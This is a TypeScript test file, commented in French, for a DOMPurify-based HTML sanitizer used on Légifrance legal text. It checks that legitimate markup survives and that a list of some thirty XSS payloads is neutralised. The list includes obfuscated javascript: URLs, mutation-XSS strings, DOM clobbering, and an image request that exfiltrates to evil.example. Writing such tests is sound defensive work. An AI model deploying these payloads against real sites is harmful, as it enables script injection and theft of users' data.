// Tests du sanitiseur HTML (DOMPurify) : contenu légitime conservé, charges hostiles neutralisées.
import { describe, it, expect } from 'vitest';
import { sanitizeHtml } from './sanitize';

/** Parse le résultat et rassemble ce qu'un attaquant chercherait à y trouver. */
function inspect(html: string) {
  const doc = new DOMParser().parseFromString(html, 'text/html');
  const all = Array.from(doc.querySelectorAll('*'));
  return {
    doc,
    tags: all.map((e) => e.tagName.toLowerCase()),
    eventAttrs: all.flatMap((e) => Array.from(e.attributes).filter((a) => /^on/i.test(a.name)).map((a) => a.name)),
    // schéma réel d'un href : le navigateur ignore espaces et caractères de contrôle dans l'URL
    hrefs: all
      .map((e) => e.getAttribute('href'))
      .filter((h): h is string => h !== null)
      // eslint-disable-next-line no-control-regex
      .map((h) => h.replace(/[\u0000-\u0020]/g, '').toLowerCase()),
  };
}

describe('sanitizeHtml — contenu légitime', () => {
  it('conserve la structure et les attributs de Légifrance', () => {
    const out = sanitizeHtml(
      '<div class="article" id="LEGIARTI1" data-num="1240"><h2>Article 1240</h2>' +
        '<p>Tout fait <em>quelconque</em> de l\'homme… <sup>1</sup></p>' +
        '<table><thead><tr><th scope="col" colspan="2">T</th></tr></thead><tbody><tr><td rowspan="2">a</td></tr></tbody></table>' +
        '<time datetime="2016-10-01">1er octobre 2016</time></div>',
    );
    for (const frag of ['class="article"', 'id="LEGIARTI1"', 'data-num="1240"', '<h2>', '<em>', '<sup>', 'colspan="2"', 'rowspan="2"', 'datetime="2016-10-01"', '<thead>']) {
      expect(out).toContain(frag);
    }
  });

  it('les liens externes s\'ouvrent dans un nouvel onglet, sans opener', () => {
    const out = sanitizeHtml('<a href="https://www.legifrance.gouv.fr/x">L</a>');
    expect(out).toContain('target="_blank"');
    expect(out).toContain('rel="noopener noreferrer"');
  });

  it('les ancres internes et mailto: sont conservées', () => {
    const out = sanitizeHtml('<a href="#note-1">n</a><a href="mailto:a@b.fr">m</a>');
    expect(out).toContain('href="#note-1"');
    expect(out).toContain('href="mailto:a@b.fr"');
  });

  it('chaîne vide', () => {
    expect(sanitizeHtml('')).toBe('');
  });
});

describe('sanitizeHtml — charges hostiles', () => {
  const PAYLOADS: Record<string, string> = {
    script: '<p>a</p><script>alert(1)</script>',
    'onerror sur img': '<img src=x onerror=alert(1)>',
    'onclick sur p': '<p onclick="alert(1)">x</p>',
    'javascript: simple': '<a href="javascript:alert(1)">x</a>',
    'javascript: casse': '<a href="JaVaScRiPt:alert(1)">x</a>',
    'javascript: saut de ligne (ancien sanitiseur : conservé)': '<a href="java&#10;script:alert(1)">x</a>',
    'javascript: tabulation': '<a href="jav&#x09;ascript:alert(1)">x</a>',
    'javascript: entité': '<a href="&#106;avascript:alert(1)">x</a>',
    'javascript: espace initial': '<a href="  javascript:alert(1)">x</a>',
    'data: html': '<a href="data:text/html,<script>alert(1)</script>">x</a>',
    vbscript: '<a href="vbscript:msgbox(1)">x</a>',
    iframe: '<iframe src="https://evil.example"></iframe>',
    'iframe srcdoc': '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
    form: '<form action="https://evil.example"><input name="q"><button>ok</button></form>',
    'svg onload': '<svg onload=alert(1)><circle/></svg>',
    'svg script': '<svg><script>alert(1)</script></svg>',
    math: '<math><mtext><script>alert(1)</script></mtext></math>',
    object: '<object data="https://evil.example"></object>',
    embed: '<embed src="https://evil.example">',
    meta: '<meta http-equiv="refresh" content="0;url=https://evil.example">',
    base: '<base href="https://evil.example/">',
    'link css': '<link rel="stylesheet" href="https://evil.example/x.css">',
    'mXSS noscript': '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    'mXSS svg/style': '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">',
    'mXSS form/math': '<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>',
    'mXSS listing': '<listing>&lt;img src=x onerror=alert(1)&gt;</listing>',
    'balise imbriquée': '<scr<script>ipt>alert(1)</scr</script>ipt>',
    'attribut style': '<p style="background:url(javascript:alert(1))">x</p>',
    'img srcset': '<img srcset="https://evil.example/x.png 1x">',
    'DOM clobbering': '<img name="body"><a id="cookie">x</a><form id="forms"></form>',
    'image distante (exfiltration)': '<img src="https://evil.example/?d=secret">',
  };

  for (const [name, payload] of Object.entries(PAYLOADS)) {
    it(`neutralise : ${name}`, () => {
      const out = sanitizeHtml(payload);
      const r = inspect(out);
      expect(r.eventAttrs, 'attributs on*').toEqual([]);
      for (const bad of ['script', 'iframe', 'object', 'embed', 'form', 'input', 'button', 'svg', 'math', 'meta', 'base', 'link', 'style', 'img']) {
        expect(r.tags, `balise <${bad}>`).not.toContain(bad);
      }
      for (const h of r.hrefs) {
        expect(h).not.toMatch(/^(javascript|vbscript|data):/);
      }
      expect(out).not.toContain('evil.example');
    });
  }

  it('le sanitiseur est idempotent (pas de mutation au second passage)', () => {
    const once = sanitizeHtml('<div class="a"><p>Texte <a href="https://x.fr">lien</a></p><script>1</script></div>');
    expect(sanitizeHtml(once)).toBe(once);
  });
});
